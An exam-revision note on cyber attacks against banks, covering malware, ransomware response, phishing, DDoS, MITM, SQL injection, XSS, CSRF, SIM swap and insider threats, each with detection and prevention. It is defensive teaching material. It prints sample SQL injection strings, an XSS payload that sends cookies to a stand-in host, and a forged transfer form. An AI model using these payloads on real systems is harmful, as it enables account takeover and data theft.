# Cyber Attacks: Scenario, Detection and Prevention (bank focus)

This note covers the attacks that bank and govt IT written exams ask about. Recent papers rarely ask "define phishing". They describe a situation in a bank ("customers' wallets are emptied after a phone call", "the website is down since morning") and ask what is happening and what the bank should do. So every section here follows the same path:

**Scenario → What is happening → How you would detect it → Prevention / response → one-line exam definition.**

Priority tags: ★★★ very likely or asked before, ★★ likely, ★ only if time.

> **Short on time? Read only the ★★★ sections.**

Related notes: [basics (CIA, AAA)](02-security-basics.md), [cryptography](04-cryptography.md), [secure network with a DMZ](01-secure-network-dmz.md).

---

## 1. Malware and its types ★★★

(Assistant Programmer 2019 asked how to protect systems from malware.)

### What happens

**Malware** (malicious software) is any program written to harm a system, steal data or take control of it. The types differ in **how they spread** and **what they do** once inside.

**Scenario:** a branch PC becomes very slow, pop-ups appear, and the antivirus reports an unknown program sending data to an outside address every few minutes.

| Type | How it spreads | What it does | Bank example |
|---|---|---|---|
| **Virus** | Attaches to a file or program; spreads when a user **runs** that file | Corrupts or deletes files | An infected Excel macro passed around by pen drive |
| **Worm** | Spreads **by itself** over the network, no user action needed | Copies itself to every reachable machine; uses up bandwidth | Moves from one branch PC to all branch PCs through an unpatched service |
| **Trojan** | Looks like useful software; user installs it willingly | Opens a hidden back door for the attacker | A fake "PDF reader update" that gives remote control |
| **Ransomware** | Usually a phishing attachment or an unpatched server | **Encrypts files** and demands payment for the key | Loan files and shared drives become unreadable |
| **Spyware** | Bundled with free software, or a trojan | Secretly watches activity and sends it out | Records which customer accounts an officer opens |
| **Keylogger** | Spyware, or a small hardware plug on the keyboard cable | Records every key press | Captures internet-banking passwords typed on a cyber-cafe PC |
| **Adware** | Bundled with free software | Shows unwanted ads; may track browsing | Pop-ups on a teller PC, slowing work |
| **Rootkit** | Installed after the attacker gains admin access | **Hides** the attacker and other malware from the OS and antivirus | Attacker's tools stay invisible for months |
| **Bot / botnet** | Any of the above turns the PC into a "bot" | The attacker's server controls thousands of bots together | The bank's PCs are used to attack another bank (DDoS) |
| **Fileless malware** | Runs in memory using built-in tools (PowerShell, macros) | Leaves no file on disk, so file scanners miss it | A macro runs a PowerShell script that steals credentials |

**Virus vs worm vs trojan** (the most common "differentiate" question):

| Point | Virus | Worm | Trojan |
|---|---|---|---|
| Needs a host file | Yes | No | No (it is the disguised program) |
| Needs user action to spread | Yes | No | Yes (user installs it) |
| Self-replicates | Yes | Yes | No |
| Main harm | Damages files | Floods network, spreads fast | Back door, data theft |

### How you would detect it

- Antivirus / **EDR** (endpoint detection and response) alerts.
- Unusual outbound traffic to unknown IP addresses (firewall and IDS logs).
- Slow systems, unknown processes, disabled antivirus, new admin accounts.

### Prevention

1. Up-to-date antivirus / EDR on every endpoint.
2. **Patch** the OS and software regularly (worms use known holes).
3. Block macros and executable attachments at the mail gateway.
4. **Least privilege:** staff do not work as administrators, so malware cannot install itself deeply.
5. Disable or control USB drives.
6. Application whitelisting on critical systems (only approved programs can run).
7. Staff awareness training; regular offline backups.

### Key points

- Virus needs a host and a user; worm spreads alone; trojan is disguised; rootkit hides; ransomware encrypts.
- **Exam line:** "Malware is software written to damage, spy on or take control of a computer system; the main types are virus, worm, trojan, ransomware, spyware, rootkit and botnet."

---

## 2. Ransomware incident response ★★★

### What happens

**Scenario:** on Sunday morning, staff at a bank's head office find every file on the shared drive renamed to `.locked`. A text file on each desktop says: "Your files are encrypted. Pay 2 Bitcoin within 48 hours." An officer had opened an email attachment named `Salary_Sheet.pdf.exe` on Thursday.

**What is happening:**

```
Phishing email → user opens .pdf.exe (a program, not a PDF)
      → ransomware runs with the user's rights
      → spreads to shared drives / other PCs
      → encrypts files with the attacker's key
      → ransom note; often data is also stolen ("double extortion")
```

The double extension `.pdf.exe` is the trick: Windows hides the known extension `.exe`, so the user sees `Salary_Sheet.pdf`.

### How you would detect it

- Many files changing to unknown extensions in a short time (EDR and file-server alerts).
- Ransom notes; users unable to open files.
- Sudden high disk activity and outbound traffic.

### Response, step by step

1. **Isolate:** disconnect the infected PCs and servers from the network (unplug LAN, turn off Wi-Fi). Do not switch them off yet; memory may hold evidence.
2. **Contain:** find other infected machines; block the attacker's IP and email sender; disable the compromised user account.
3. **Report:** inform the incident response team, senior management and, for a bank, the regulator (Bangladesh Bank) and the national CERT as required.
4. **Preserve evidence:** save logs, the malicious email, the ransom note and disk images for investigation.
5. **Eradicate:** remove the malware; rebuild affected machines from clean images; patch the hole that let it in.
6. **Recover:** restore data from **clean, offline backups**, test them, then bring systems back in order of priority.
7. **Do not pay the ransom:** payment does not guarantee a working key, funds crime and marks the bank as a payer for future attacks.
8. **Lessons learned:** reset passwords, fix email filtering, train staff, review backups.

### Prevention

- **Offline / immutable backups** (3-2-1 rule: 3 copies, 2 media, 1 off-site), tested regularly.
- Email filtering of executable attachments; show file extensions on all PCs.
- Patching, least privilege, network segmentation so it cannot spread everywhere.

### Key points

- The order to remember: **isolate → contain → report → preserve evidence → eradicate → recover → lessons learned.**
- **Exam line:** "Ransomware encrypts the victim's data and demands payment for the decryption key; the defence is prevention plus tested offline backups, not paying."

---

## 3. Phishing and its types ★★★

### What happens

**Phishing** tricks a person into giving away secrets (password, PIN, OTP) or running malware, by pretending to be someone trusted. It attacks **people**, not software, so it is a form of **social engineering**.

**Scenario:** many MFS customers complain that their wallets were emptied within minutes. Each got a call: "I am calling from the company. Your account will be blocked. Tell me the OTP we just sent to verify." The OTP was actually for resetting their PIN.

```
Attacker calls, posing as company staff
      → triggers a real OTP (PIN reset / new device login)
      → victim reads the OTP out
      → attacker resets PIN, logs in, sends money to other wallets
      → cash-out through agents within minutes
```

**Types:**

| Type | Channel / target | Example |
|---|---|---|
| Email phishing | Mass email | "Your account is suspended, log in here" with a fake bank link |
| **Spear phishing** | Email to **one chosen person**, using personal details | A fake email to a branch manager naming his real regional head |
| **Whaling** | Spear phishing aimed at **top executives** | A fake "urgent wire transfer" from the "MD" to the CFO |
| **Smishing** | SMS | "You won Tk 50,000, click this link" |
| **Vishing** | Voice call | The MFS fake-call scenario above |
| Clone phishing | Copy of a real email the victim received, with the link or attachment swapped | A real payment advice re-sent with a malicious attachment |
| Pharming | Redirects users to a fake site even when they type the right address (DNS poisoning) | bank.com opens a look-alike site |

### How you would detect it

- Sender address or link domain does not match (bank-bd.com vs bank.com.bd).
- Urgency, threats, prizes, requests for PIN/OTP (real banks never ask for these).
- Many customers reporting the same call or SMS; many PIN resets from new devices.

### Prevention / response

- **Customers:** never share PIN or OTP with anyone; call the official hotline; check URLs.
- **Bank / MFS:** awareness campaigns; OTP messages that say "Never share this code. We will never ask for it"; delay and alert on PIN reset from a new device; limits on transfers after a reset; fraud monitoring of fast cash-outs.
- **Staff:** email filtering, link scanning, **MFA** (a stolen password alone is not enough), phishing simulations, a simple way to report suspicious emails.

### Key points

- Phishing attacks human trust; technology reduces it, **awareness** stops it.
- **Exam line:** "Phishing is a social engineering attack in which the attacker poses as a trusted party to trick the victim into revealing credentials or installing malware."

---

## 4. DoS and DDoS ★★★

### What happens

**Scenario:** from 10 am on salary day, the bank's internet-banking site does not load. The servers show 100% CPU and the link to the Internet is full, but no data has been stolen.

A **Denial of Service (DoS)** attack floods a server or network with so much traffic or so many requests that real users cannot be served. It attacks **availability**. In a **Distributed DoS (DDoS)**, the flood comes from thousands of machines at once, usually a **botnet** of infected PCs, cameras and routers.

```
DoS:   [one attacker] ════════════► [bank server]  (overloaded)

DDoS:  [bot][bot][bot][bot]...
          ╲   │    │   ╱
           ═══════════════►  [bank server]  (overloaded)
```

### 4.1 The four common forms, one by one

**Memory hook: what does the attacker fill up?** Every flood fills one thing that the server has only a limited amount of.

| Attack | What gets filled | Think of it as |
|---|---|---|
| UDP / ICMP flood | The **pipe**: the Internet link's bandwidth | Too much water for the pipe |
| SYN flood | The server's **connection table** (memory for half-open connections) | Every chair booked, no one sits |
| HTTP flood | The **application**: CPU and database work per page | Real-looking work, too much of it |
| Amplification | The **pipe**, using other people's servers to multiply the traffic | Small question, huge answer, sent to the victim |

So there are three layers: **pipe (network) → connection (TCP) → application (HTTP)**. Amplification is a trick to fill the pipe harder.

#### (a) UDP / ICMP flood: fill the pipe

**Background:** a bank's Internet link has a fixed size, say 1 Gbps. Everything, good or bad, must pass through it.

**What happens:**
1. Thousands of bots send huge numbers of junk packets: UDP packets to random ports, or ICMP "ping" (echo request) packets.
2. Together they send, say, 20 Gbps at a 1 Gbps link.
3. The link is full. Real customers' packets are dropped **before they even reach the server**, like cars stuck in a jam before the gate.
4. For UDP to a closed port, the server also wastes work replying "port unreachable" to each one.

**Symptom:** the Internet link graph is at 100%; the servers behind it may be almost idle.

**Defence:** the bank's own firewall **cannot help**, because the link is already full before the firewall sees the packets. The traffic must be dropped **upstream**: ask the ISP to filter, or use a **scrubbing / anti-DDoS service** with a much bigger pipe. Block or rate-limit ICMP and unused UDP ports.

**Exam sentence:** "A UDP or ICMP flood sends more junk packets than the Internet link can carry, so legitimate traffic is dropped; it must be filtered upstream by the ISP or a scrubbing service."

#### (b) SYN flood: fill the connection table

**Background, the TCP three-way handshake.** Before any web page loads, TCP opens a connection in three steps:

```
Client                     Server
  │ ── SYN ──────────────►   │   "I want to connect"
  │ ◄───────────── SYN-ACK ─ │   "OK" + server saves a slot in its table
  │ ── ACK ──────────────►   │   "Confirmed": connection is open
```

After sending SYN-ACK, the server **keeps a slot** in its connection table and waits (often 30–60 seconds) for the final ACK. This waiting connection is called **half-open**. The table has a limited number of slots.

**What happens:**
1. The attacker sends thousands of SYN packets per second, usually with **fake (spoofed) source IPs**.
2. For each, the server sends SYN-ACK to the fake IP and reserves a slot.
3. The final ACK **never comes**, because the fake IP never asked for anything.
4. All slots fill with half-open connections. A real customer's SYN finds **no free slot** and is refused.

```
Server's connection table
[half-open][half-open][half-open][half-open] ... FULL
Real customer: SYN → "no room" → site does not load
```

**Symptom:** `netstat` shows a very large number of connections in the **SYN_RECEIVED** state; bandwidth may be only moderate.

**Defence:**
- **SYN cookies:** the server stores nothing after SYN. It encodes the connection details inside the SYN-ACK's sequence number; only when a real ACK comes back does it create the connection. Fake SYNs then cost no memory.
- Shorter timeout for half-open connections, bigger table, firewall or load balancer that completes the handshake first (SYN proxy).

**Exam sentence:** "A SYN flood sends many SYN packets without completing the handshake, filling the server's table of half-open connections; SYN cookies defend against it."

#### (c) HTTP flood: fill the application

**Background:** one page request like "show my statement" or "search" can make the server run code and several database queries. This is far costlier for the server than for the sender.

**What happens:**
1. Bots complete the TCP handshake properly and send **real-looking HTTP requests**: GET the login page, POST a search, reload the statement page.
2. Each request is valid, so the firewall lets it through; it looks like a busy customer.
3. Thousands of bots doing this keep the web and database servers at **100% CPU**.
4. Real customers' requests wait in the queue and time out.

**Symptom:** CPU and database load very high, bandwidth only somewhat high; web logs show the same few URLs hit again and again, odd user agents, no normal browsing pattern (no images or CSS loaded, no real login completing).

**Why it is hardest to stop:** each request looks legitimate, so you cannot just block a port or protocol.

**Defence:** **WAF** (web application firewall) rules, **rate limiting** per IP or per session, **CAPTCHA** or JavaScript challenge for suspicious clients, **caching / CDN** so repeated pages do not reach the database, bot detection.

**Exam sentence:** "An HTTP flood sends large numbers of valid-looking web requests that exhaust the server's CPU and database; it is stopped with a WAF, rate limiting, challenges and caching."

#### (d) Amplification (reflection) attack: multiply the traffic

**Background, two facts:**
- **UDP has no handshake**, so a packet's source IP can be faked (spoofed) easily.
- Some public UDP services give a **big reply to a small question**. A small DNS query (about 60 bytes) asking for "all records" (ANY) can get a reply of about 3,000 bytes: about **50 times bigger**. NTP and memcached can be even worse.

**What happens:**
1. The attacker sends small DNS queries to thousands of open DNS servers on the Internet.
2. In each query the **source IP is faked as the bank's IP**.
3. Each DNS server thinks the bank asked, and sends its **large reply to the bank**.
4. The bank receives about 50 times more traffic than the attacker sent. Its link fills up.

```
Attacker ── small query (from: bank's IP, faked) ──► open DNS servers
                                                        │
Bank ◄════════ huge replies (50× bigger) ═══════════════┘
```

**Two features to write:** **reflection** (the traffic comes from innocent third-party servers, not the attacker, so the attacker is hidden) and **amplification** (the traffic is multiplied).

**Defence:** same as a bandwidth flood: upstream filtering and scrubbing, and block unexpected DNS or NTP replies that the bank never asked for. On the Internet side: ISPs should drop packets with spoofed source IPs (ingress filtering, BCP 38), and server owners should not run open resolvers.

**Exam sentence:** "In a DNS amplification attack, the attacker sends small queries with the victim's spoofed IP to open DNS servers, which send much larger replies to the victim and flood its link."

#### 4.2 How to write it in the exam

For a question like "the site is down, what attack and how do you stop it?", write in this order:

1. **Name it:** DDoS, an attack on availability.
2. **Match the symptom to the type:** link full, so bandwidth flood or amplification; many SYN_RECEIVED connections, so SYN flood; CPU and database at 100% with valid-looking requests, so HTTP flood.
3. **Explain the mechanism in 2–3 lines** using the sentences above.
4. **Immediate response:** call the ISP or anti-DDoS provider, turn on scrubbing, rate-limit, block bad sources, keep core banking isolated.
5. **Long-term:** CDN, WAF, SYN cookies, spare capacity, a DDoS response plan, monitoring.
6. **Rule out the flash crowd** (for example, salary day) by looking at where the traffic comes from and whether logins are real.

| Point | DoS | DDoS |
|---|---|---|
| Sources | One machine | Many machines (botnet), often across countries |
| Traffic size | Limited by one machine | Very large |
| Blocking | Easy: block one IP | Hard: thousands of IPs, looks like real users |
| Tracing the attacker | Easier | Hard |
| Defence | Firewall rule, rate limit | DDoS protection service, scrubbing, CDN, ISP help |

### How you would detect it

- Sudden traffic spike far above normal; many requests from unusual countries or IPs.
- Server resources full, but no sign of a break-in; many half-open connections (SYN flood).

### Prevention / response

- **Rate limiting** per IP; firewall and **IPS** rules; SYN cookies.
- **DDoS protection / scrubbing service** or a CDN that absorbs traffic before it reaches the bank.
- Load balancing and spare capacity; ask the **ISP** to filter upstream.
- Keep critical services (core banking, RTGS links) on separate networks so the public site going down does not stop them.

### Key points

- DoS/DDoS steal nothing; they attack **availability**.
- **Exam line:** "A DDoS attack makes a service unavailable by flooding it with traffic from many compromised machines at once."

---

## 5. Man-in-the-middle (MITM) ★★★

(Assistant Programmer 2023 asked the MITM attack on Diffie-Hellman; that specific case is worked in [cryptography](04-cryptography.md).)

### What happens

**Scenario:** an officer checks the bank's admin portal from a hotel's free Wi-Fi named "Hotel_Guest_Free". Next day the attacker logs in with the officer's password.

In a MITM attack the attacker secretly sits **between two parties**. Each side thinks it talks to the other, but every message passes through the attacker, who can **read** and even **change** it.

```
Normal:   Officer ─────────────────────► Bank server

MITM:     Officer ──► [ Attacker ] ──► Bank server
                    reads / changes
```

**How the attacker gets in the middle:**
- **Rogue Wi-Fi / evil twin:** a fake hotspot with a trusted-looking name.
- **ARP spoofing** (on a LAN): the attacker tells every PC "I am the router's MAC address", so traffic goes through him.
- **DNS spoofing:** the victim's bank.com resolves to the attacker's IP.
- **SSL stripping:** the attacker turns the victim's HTTPS connection into plain HTTP, so everything is readable.

### How you would detect it

- Browser certificate warnings; the padlock missing on a banking site.
- Duplicate MAC addresses in the ARP table; IDS alerts for ARP spoofing.
- Logins for the same user from two places at once.

### Prevention

- **HTTPS / TLS everywhere**, with **HSTS** (forces the browser to use HTTPS, defeating SSL stripping); never click through certificate warnings.
- **VPN** on public Wi-Fi; staff must not use open Wi-Fi for bank systems.
- **MFA**, so a stolen password alone is not enough.
- On the LAN: dynamic ARP inspection and port security on switches; DNSSEC.
- For key exchange: **authenticated** Diffie-Hellman (with certificates / digital signatures).

### Key points

- MITM breaks **confidentiality** (reading) and **integrity** (changing).
- **Exam line:** "In a man-in-the-middle attack, the attacker secretly relays and possibly alters communication between two parties who believe they are talking directly."

---

## 6. SQL injection ★★★

### What happens

**Scenario:** the bank's loan-status web page lets a customer type an account number. The security team finds log entries where the "account number" was `1' OR '1'='1`, and the page returned every customer's loan details.

The application builds an SQL query by **pasting user input into the query text**. If the input contains SQL, the database runs it as code.

Vulnerable login code (Java-like):

```java
String q = "SELECT * FROM users WHERE username = '" + user +
           "' AND password = '" + pass + "'";
```

The attacker types the username `admin' --` (and any password). The query becomes:

```sql
SELECT * FROM users WHERE username = 'admin' --' AND password = '...'
```

`--` starts a comment in SQL, so the password check is **removed**: the attacker logs in as admin.

With `' OR '1'='1` in the password field:

```sql
... WHERE username = 'x' AND password = '' OR '1'='1'
```

`'1'='1'` is always true, so the condition is true for every row.

Worse inputs can read other tables (`UNION SELECT ...`) or delete data (`'; DROP TABLE accounts; --`).

### How you would detect it

- Quotes, `--`, `OR 1=1`, `UNION` in input fields and web logs.
- Database error messages shown to users; a **WAF** (web application firewall) alert.

### Prevention

1. **Prepared statements (parameterised queries):** the query structure is fixed first; user input is sent separately and treated only as data.

```java
PreparedStatement ps = con.prepareStatement(
    "SELECT * FROM users WHERE username = ? AND password_hash = ?");
ps.setString(1, user);
ps.setString(2, hash(pass));
ResultSet rs = ps.executeQuery();
```

2. **Input validation:** an account number must be digits only, a fixed length.
3. **Least privilege** for the database account the website uses (it cannot drop tables).
4. Do not show database errors to users; use a **WAF**; store only password **hashes**.

### Key points

- Cause: user input mixed into the SQL code. Fix: keep code and data separate (prepared statements).
- **Exam line:** "SQL injection inserts malicious SQL through an input field so that the database executes it; it is prevented mainly by parameterised queries and input validation."

---

## 7. Cross-site scripting (XSS) ★★★

### What happens

**Scenario:** the bank's customer feedback page shows the latest comments. An attacker posts a "comment" containing a script. Every customer who opens the page has their session cookie silently sent to the attacker, who then opens their accounts.

XSS happens when a website puts **user input into a web page without encoding it**, so the browser runs it as JavaScript. The script runs **in the victim's browser**, with the trusted site's rights: it can read cookies, change the page, or send requests as the user.

A harmful comment:

```html
<script>new Image().src="http://evil.example/c?="+document.cookie</script>
```

| Type | Where the script lives | Example |
|---|---|---|
| **Stored (persistent)** | Saved on the server (comment, profile name), served to every visitor | The feedback page above; hits many users |
| **Reflected** | In a link; the server echoes it back in the reply at once | `bank.com/search?q=<script>...</script>` sent by email; hits whoever clicks |
| **DOM-based** | The page's own JavaScript writes the input into the page | A script reads `location.hash` and inserts it with `innerHTML` |

### How you would detect it

- `<script>`, `onerror=`, `javascript:` in stored content or URLs; WAF alerts.
- Customers' sessions used from unknown IPs.

### Prevention

- **Output encoding:** show `<` as `&lt;` etc., so input is displayed as text, never run.
- Input validation (names contain letters, not tags).
- **HttpOnly** cookies (JavaScript cannot read them), **Content Security Policy** (the browser runs only scripts from approved sources).
- Use frameworks that encode automatically.

### Key points

- SQL injection attacks the **database**; XSS attacks the **users' browsers**.
- **Exam line:** "XSS injects malicious script into a trusted website so that it runs in other users' browsers; it is prevented by output encoding, input validation and Content Security Policy."

---

## 8. Cross-site request forgery (CSRF) ★★

### What happens

**Scenario:** a customer is logged in to internet banking in one tab. In another tab he opens a "free prize" page. Later he finds Tk 20,000 transferred to an unknown account, with no login from a new device.

The browser automatically sends the bank's **session cookie** with every request to the bank, whichever page started the request. The attacker's page hides a form that posts to the bank:

```html
<form action="https://bank.example/transfer" method="POST" id="f">
  <input name="to" value="ATTACKER_ACCOUNT">
  <input name="amount" value="20000">
</form>
<script>document.getElementById("f").submit();</script>
```

The bank sees a valid request with a valid cookie and performs the transfer. The attacker never sees the response; he only needs the action to happen.

### How you would detect it

- Transfers whose **Referer/Origin** header is not the bank's own site.
- Complaints of transfers the customer did not make, with no new login.

### Prevention

- **CSRF token:** a random secret value placed in each form and checked by the server; the attacker's page cannot know it.
- **SameSite cookies** (`SameSite=Lax` or `Strict`): the browser does not send the cookie on requests started by other sites.
- **Re-authentication or OTP** for sensitive actions such as transfers; check the Origin header.

| Point | XSS | CSRF |
|---|---|---|
| Attacker's code runs | In the victim's browser, on the bank's page | On the attacker's own page |
| Abuses | The user's trust in the site | The site's trust in the user's browser (cookie) |
| Main fix | Output encoding, CSP | CSRF token, SameSite cookie |

**Exam line:** "CSRF tricks a logged-in user's browser into sending an unwanted request to a trusted site, using the user's existing session."

---

## 9. Password attacks: brute force, dictionary, credential stuffing ★★

### What happens

**Scenario:** the internet-banking login log shows 40,000 failed logins in one night, spread over 8,000 different usernames, with a few successes.

| Attack | How it works |
|---|---|
| **Brute force** | Try every possible password: aaaa, aaab, ... Slow for long passwords |
| **Dictionary** | Try common passwords and words: 123456, password, bangladesh1971 |
| **Credential stuffing** | Use username-password pairs **leaked from another site**; works because people reuse passwords |
| **Password spraying** | Try one common password against **many** accounts, to avoid lockouts |
| Offline cracking | Attacker steals the password-hash file and guesses offline at high speed |

The scenario above (many usernames, few tries each) is credential stuffing or spraying.

### Detection

- Many failed logins; logins from unusual IPs or countries; one IP trying many accounts.

### Prevention

- **MFA** (the strongest single fix), account **lockout** or increasing delay after failed attempts, **CAPTCHA**.
- Strong password policy (length matters most); check new passwords against leaked-password lists.
- Store passwords as **salted, slow hashes** (bcrypt, Argon2), so a stolen hash file is hard to crack.

**Exam line:** "A brute-force attack guesses passwords systematically until one works; it is defeated by long passwords, lockout, MFA and salted hashing."

---

## 10. Spoofing: IP, DNS, ARP, email ★★

### What happens

**Spoofing** means **faking an identity** so that a message or packet appears to come from someone trusted.

| Type | What is faked | Used for | Defence |
|---|---|---|---|
| **IP spoofing** | Source IP address in packets | Hide the attacker; DDoS amplification; bypass IP-based trust | Ingress/egress filtering at routers; no trust based on IP alone |
| **DNS spoofing (cache poisoning)** | DNS answer: a name points to the attacker's IP | Send users of bank.com to a fake site (pharming) | **DNSSEC**; patched DNS servers; HTTPS certificate checks |
| **ARP spoofing** | ARP reply: the attacker's MAC claims a trusted IP (e.g. the gateway) | MITM on a LAN | Dynamic ARP inspection; static ARP for critical hosts; port security |
| **Email spoofing** | The "From" address | Phishing, CEO fraud | **SPF, DKIM, DMARC** on the bank's domain; mail filtering |
| Caller-ID spoofing | The phone number shown | Vishing: the call appears to come from the bank's hotline | Awareness: hang up and call the official number |

**Scenario:** customers receive emails that show the bank's real address `info@bank.com.bd` in the From field, asking them to update KYC. The fix on the bank's side is to publish SPF, DKIM and DMARC records so receiving mail servers reject mail that claims to be from the bank but is not sent by the bank's servers.

**Exam line:** "Spoofing is faking the identity of a trusted source, such as an IP address, DNS reply, MAC address or email sender."

---

## 11. Zero-day attack ★★

### What happens

**Scenario:** a bank's fully patched servers, with updated antivirus, are still broken into through a flaw in the VPN gateway that the vendor did not know about.

A **zero-day vulnerability** is a flaw that the vendor does not know about, or has not fixed yet: defenders have had **zero days** to patch it. A **zero-day exploit** is the attack code that uses it. Signature-based antivirus cannot catch it, because no signature exists yet.

### Detection

- **Behaviour-based** detection: EDR, anomaly detection in the SIEM, IPS watching for unusual actions (a VPN gateway suddenly starting a shell).

### Prevention / limiting damage

- **Defence in depth:** segmentation and least privilege, so one hole does not expose everything.
- Reduce the attack surface: turn off unused services; put management interfaces off the Internet.
- Virtual patching with a WAF or IPS; apply vendor fixes as soon as they are released; threat-intelligence feeds.
- Tested backups and an incident-response plan.

**Exam line:** "A zero-day attack exploits a vulnerability unknown to the vendor, so no patch or signature exists; it is contained by layered defence and behaviour-based detection."

---

## 12. Session hijacking ★★

### What happens

After login, a website identifies the user by a **session ID** (usually in a cookie). Whoever holds that ID **is** the user, without needing the password or OTP.

**Scenario:** a customer logs in on a cyber-cafe PC, closes the browser tab without logging out, and leaves. The next user reopens the tab and is still logged in. Or an attacker steals the session cookie through XSS or on open Wi-Fi.

Ways to steal a session: XSS (reading the cookie), sniffing unencrypted traffic, MITM, **session fixation** (the attacker sets a known session ID before the victim logs in), or an unattended logged-in device.

### Prevention

- HTTPS everywhere; cookies marked **Secure** and **HttpOnly** (and SameSite).
- **Issue a new session ID at login** (stops fixation); long random IDs.
- **Session timeout** after a few minutes idle; explicit logout that destroys the session on the server.
- Bind sessions to the device; ask for OTP again for transfers.

**Exam line:** "Session hijacking is taking over a user's authenticated session by stealing or guessing the session ID."

---

## 13. SIM swap attack ★★

### What happens

**Scenario:** a customer's phone suddenly shows "No service". Within an hour, his bank account and MFS wallet are emptied. The bank's logs show a new device login confirmed by OTP.

```
Attacker collects victim's details (phishing, social media, leaked data)
    → goes to the mobile operator with fake ID / bribed agent
    → gets a replacement SIM for the victim's number
    → victim's SIM stops working
    → all OTP SMS now go to the attacker
    → attacker resets internet-banking / MFS PIN and transfers money
```

SMS OTP assumes "whoever holds this number is the customer". A SIM swap breaks that assumption.

### Detection / prevention

- **Bank:** check with the operator whether the SIM was changed recently (SIM-change check) and block or hold high-value transfers for 24–48 hours after a swap; alert on new-device login; **device binding**; prefer app-based OTP or push approval over SMS.
- **Operator:** strict biometric verification before SIM replacement.
- **Customer:** act at once if the phone loses service unexpectedly; do not post personal details publicly.

**Exam line:** "In a SIM swap attack, the attacker takes over the victim's phone number to receive OTPs and take over financial accounts."

---

## 14. Insider threat and data exfiltration ★★

### What happens

**Scenario:** the bank's firewall allows outgoing HTTPS for all staff. An officer in the card department uploads a file of 200,000 customer card records to a personal cloud storage account over HTTPS. The firewall sees only normal encrypted web traffic and lets it through.

An **insider threat** comes from someone with legitimate access: an employee, a contractor or a vendor. It can be **malicious** (stealing or selling data, sabotage) or **accidental** (sending a file to the wrong person). **Data exfiltration** means moving data out of the organisation without permission.

### Detection

- **DLP** (data loss prevention): inspects outgoing email, web uploads and USB copies for sensitive patterns (card numbers, NID numbers) and blocks or alerts.
- **SIEM / UEBA** (user behaviour analytics): an officer downloading far more records than usual, at odd hours.
- TLS inspection at the proxy for staff web traffic (with a clear policy), so the content of HTTPS uploads can be checked.

### Prevention

- **Least privilege** and **need-to-know**: card staff see only masked card numbers unless required.
- **Separation of duties** and the **maker-checker** rule for sensitive actions.
- Block personal cloud storage and USB drives; data masking and encryption.
- Access reviews; remove access at once when staff leave; logging and audits that staff know about.

**Exam line:** "An insider threat is a security risk from a person with authorised access; it is reduced by least privilege, separation of duties, monitoring and DLP."

---

## 15. Buffer overflow ★

### What happens

A program reserves a fixed-size buffer (for example 16 bytes for a name) but copies input into it **without checking the length**. Extra bytes overwrite the memory next to the buffer, which may include the **return address** of the function. A crafted input can make the program jump to the attacker's code.

```c
char name[16];
gets(name);          /* dangerous: no length limit */
```

**Prevention:** check lengths; use safe functions (`fgets(name, sizeof name, stdin)`, `strncpy`, `snprintf`); compiler **stack canaries**; **ASLR** (random memory layout) and **DEP/NX** (data memory cannot be executed); memory-safe languages (Java, Python, Rust).

**Exam line:** "A buffer overflow writes more data into a buffer than it can hold, overwriting nearby memory and possibly the return address."

---

## 16. Server-side request forgery (SSRF) ★

### What happens

A web feature fetches a URL given by the user (for example "import a statement from this link"). The attacker gives an **internal** address instead, such as `http://10.0.0.5/admin` or the cloud metadata address `http://169.254.169.254/`. The **server** makes the request from inside the network, reaching systems the attacker cannot reach directly.

**Prevention:** allow-list of permitted domains; block internal and metadata IP ranges; put the fetching service in an isolated network segment; do not return raw responses to the user.

**Exam line:** "SSRF makes a server send requests to internal systems on the attacker's behalf."

---

## 17. Types of hackers ★

| Type | Permission | Intent |
|---|---|---|
| **White hat** (ethical hacker) | Has written permission | Finds weaknesses to fix them (penetration testing, VAPT) |
| **Black hat** | None | Steals, damages, extorts for gain |
| **Grey hat** | None | Breaks in without permission but usually reports the flaw, sometimes asking for a fee |
| Script kiddie | None | Uses others' ready-made tools with little skill |
| Hacktivist | None | Attacks for political or social causes (defacing sites, DDoS) |
| State-sponsored | Government backing | Espionage or large thefts (the 2016 Bangladesh Bank heist was attributed to such a group) |

---

## 18. How to answer an attack scenario in the exam

Use these five headings, in this order:

1. **Attack identified:** name it in one line ("This is a vishing attack combined with OTP theft").
2. **How it works:** 3–4 numbered steps, or a small flow diagram.
3. **Impact:** which CIA goal is hit and what the bank loses (money, data, reputation, regulatory fine).
4. **Immediate response:** isolate / block / reset / inform.
5. **Prevention:** 4–5 controls, mixing **technical** (MFA, WAF, patching) and **people/process** (awareness, maker-checker, policy).

End with one line such as: "A layered defence of technology and trained staff reduces this risk."

---

## Summary table

| Attack | CIA goal hit | Main prevention |
|---|---|---|
| Virus / worm / trojan | C, I, A | Antivirus/EDR, patching, least privilege |
| Ransomware | A (and C if data stolen) | Offline backups, email filtering, segmentation |
| Phishing / vishing / smishing | C | Awareness, MFA, never share OTP |
| DoS / DDoS | A | Rate limiting, DDoS protection, redundancy |
| MITM | C, I | TLS + HSTS, VPN, MFA, ARP inspection |
| SQL injection | C, I | Prepared statements, input validation |
| XSS | C, I | Output encoding, CSP, HttpOnly cookies |
| CSRF | I | CSRF token, SameSite cookie, re-auth |
| Brute force / credential stuffing | C | MFA, lockout, salted slow hashes |
| Spoofing (IP/DNS/ARP/email) | C, I | Filtering, DNSSEC, ARP inspection, SPF/DKIM/DMARC |
| Zero-day | C, I, A | Defence in depth, behaviour-based detection |
| Session hijacking | C, I | Secure/HttpOnly cookies, new ID at login, timeout |
| SIM swap | C (account takeover) | SIM-change check, device binding, app OTP |
| Insider / exfiltration | C | Least privilege, DLP, monitoring |
| Buffer overflow | C, I, A | Bounds checking, ASLR, DEP |
| SSRF | C | URL allow-list, block internal ranges |

---

## Revision sheet

- Virus needs host + user; worm spreads alone; trojan disguised; rootkit hides; ransomware encrypts; botnet = remote-controlled bots.
- Ransomware response: isolate → contain → report → preserve evidence → eradicate → recover from offline backup → lessons; do not pay.
- Phishing = social engineering; spear = one target; whaling = executives; smishing = SMS; vishing = voice.
- DoS = one source; DDoS = many (botnet); both hit availability.
- MITM: rogue Wi-Fi, ARP spoofing, DNS spoofing, SSL stripping; stop with TLS + HSTS, VPN, MFA.
- SQLi: `' OR '1'='1`, `admin' --`; fix with prepared statements.
- XSS: script runs in users' browsers; stored vs reflected; fix with output encoding and CSP.
- CSRF: forged request using the victim's cookie; fix with CSRF token and SameSite.
- Credential stuffing uses leaked passwords; MFA is the strongest fix.
- Zero-day: no patch yet; defence in depth.
- SIM swap steals SMS OTPs; check for recent SIM change.
- Insider + HTTPS upload: DLP, least privilege, behaviour monitoring.

---

